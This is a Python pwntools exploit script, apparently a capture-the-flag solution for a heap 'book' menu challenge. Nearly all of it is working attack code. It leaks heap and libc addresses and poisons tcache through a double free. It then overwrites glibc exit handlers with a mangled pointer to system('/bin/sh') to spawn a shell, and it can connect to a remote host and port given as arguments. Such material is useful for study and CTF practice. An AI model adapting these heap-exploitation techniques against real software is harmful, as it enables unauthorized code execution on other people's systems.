from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chall_patched"
context.binary = exe = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

rol = lambda val, r_bits, max_bits: \
    (val << r_bits%max_bits) & (2**max_bits-1) | \
    ((val & (2**max_bits-1)) >> (max_bits-(r_bits%max_bits)))

def encrypt(v, key):
    return p(rol(v ^ key, 0x11, 64))

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def sa(rgx, _data):
    chall.sendafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def add(idx, _size, content):
    sla(b'> ', b'1')
    sla(b'book: ', str(idx).encode())
    sla(b'book: ', str(_size).encode())
    sa(b'book: ', content)

def remove(idx):
    sla(b'> ', b'2')
    sla(b'book: ', str(idx).encode())

def view(idx):
    sla(b'> ', b'3')
    sla(b'book: ', str(idx).encode())

def _exit():
    sla(b'> ', b'4')

def find_base(leak):
    result = ((leak >> 12) ^ leak) >> (8 * 3)
    result = (result << 12) + (((leak >> 12) ^ (result & 0xfff)) & 0xfff)
    return result

def main():
    add(0, 0x58, b'A' * 0x58)
    add(1, 0x58, b'B' * 0x58)
    remove(0)
    remove(1)
    add(0, 0x58, b'B')
    view(0)
    chall.recvuntil(b'Content: ')
    leak_heap = find_base(int.from_bytes(chall.recvline().strip(), 'little'))
    log.info(f"leak_heap: {hex(leak_heap)}")
    remove(0)
    for i in range(9):
        add(i, 0x98, b'A' * 0x98)
    for i in range(8):
        remove(i)
    add(9, 0x28, b'A')
    view(9)
    chall.recvuntil(b'Content: ')
    libc.address = int.from_bytes(chall.recvline().strip(), 'little') - 0x21ad41
    log.info(f"libc.address: {hex(libc.address)}")
    for i in range(8):
        add(i, 0x98, b'A' * 0x98)
    for i in range(2):
        add(i, 0x58, b'A' * 0x58)
    add(0, 0x68, b'A' * 0x68)
    for i in range(9):
        add(i, 0x78, b'A' * 0x78)
    for i in range(7):
        remove(i)
    remove(7)
    remove(8)
    remove(7)
    add(0, 0x138, b'A' * 0x138)
    add(1, 0x148, b'A' * 0x148)
    remove(0)
    remove(1)
    for i in range(7):
        add(i, 0x78, b'A' * 0x78)
    target = (leak_heap << 12) + 0x120
    add(0, 0x78, p(target ^ leak_heap) * (0x78 >> 3))
    add(0, 0x78, p(target ^ leak_heap) * (0x78 >> 3))
    add(0, 0x78, p(target ^ leak_heap) * (0x78 >> 3))
    add(0, 0x78, p(libc.address - 0x2890) + p(libc.address + 0x21bf00))
    add(0, 0x138, p(0))
    onexit_func = p(0) + p(1) + p(4) + encrypt(libc.sym['system'], 0) + p(next(libc.search(b'/bin/sh\x00'))) + p(0)
    add(0, 0x148, onexit_func)
    _exit()
    check()

if __name__ == "__main__":
    main()
